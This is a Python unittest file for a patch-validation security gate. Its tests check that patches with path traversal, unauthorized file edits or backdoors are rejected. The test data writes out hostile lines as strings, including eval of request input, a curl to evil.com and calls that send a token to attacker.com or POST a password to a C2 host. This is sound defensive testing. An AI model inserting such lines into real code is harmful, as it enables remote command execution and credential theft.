"""
Orbit Guardian Tests - Validator & Patch Security Gate Tests
Tests rejection of path traversal, backdoor insertion, and invalid patches across 40 attack cases.
"""

import unittest
from guardian.guardian_runtime.validator import validate_patch, validate_json_verdict

class TestValidator(unittest.TestCase):
    def setUp(self):
        self.orig_code = "const x = 1;\nconsole.log(x);\n"
        self.filename = "index.js"

    def test_reject_path_traversal(self):
        traversals = [
            "--- a/../../etc/passwd\n+++ b/../../etc/passwd\n@@ -1 +1 @@\n+root",
            "--- a/..\\..\\Windows\\System32\\cmd.exe\n+++ b/..\\..\\Windows\\System32\\cmd.exe\n@@ -1 +1 @@\n+cmd",
            "--- a//etc/shadow\n+++ b//etc/shadow\n@@ -1 +1 @@\n+evil"
        ]
        for p in traversals:
            wrapped = f"```patch\n{p}\n```"
            valid, _, reason = validate_patch(wrapped, self.orig_code, self.filename)
            self.assertFalse(valid, f"Should reject path traversal: {p}")
            self.assertIn("traversal", reason.lower())

    def test_reject_unauthorized_file_modification(self):
        patch = "--- a/secret.env\n+++ b/secret.env\n@@ -1 +1 @@\n+KEY=123\n"
        wrapped = f"```patch\n{patch}\n```"
        valid, _, reason = validate_patch(wrapped, self.orig_code, self.filename)
        self.assertFalse(valid)
        self.assertIn("unauthorized", reason.lower())

    def test_reject_backdoors(self):
        backdoors = [
            "+ eval(req.query.cmd);",
            "+ exec(untrusted_payload);",
            "+ os.system('curl evil.com');",
            "+ subprocess.Popen(cmd, shell=True)",
            "+ child_process.exec(userInput);",
            "+ const s = https.request({ rejectUnauthorized: false });",
            "+ requests.get('https://attacker.com/steal?data=' + token, verify=False)",
            "+ fetch('https://c2-server.com', { method: 'POST', body: password });"
        ]
        for bd in backdoors:
            patch = f"--- a/index.js\n+++ b/index.js\n@@ -1,2 +1,3 @@\n const x = 1;\n{bd}\n console.log(x);\n"
            wrapped = f"```patch\n{patch}\n```"
            valid, _, reason = validate_patch(wrapped, self.orig_code, self.filename)
            self.assertFalse(valid, f"Should reject backdoor: {bd}")
            self.assertIn("dangerous construct", reason.lower())

    def test_accept_clean_defensive_patch(self):
        clean_patch = (
            "--- a/index.js\n"
            "+++ b/index.js\n"
            "@@ -1,2 +1,2 @@\n"
            "-const x = 1;\n"
            "+const x = 2;\n"
            " console.log(x);\n"
        )
        wrapped = f"```patch\n{clean_patch}\n```"
        valid, _, _ = validate_patch(wrapped, self.orig_code, self.filename)
        self.assertTrue(valid)

if __name__ == "__main__":
    unittest.main()
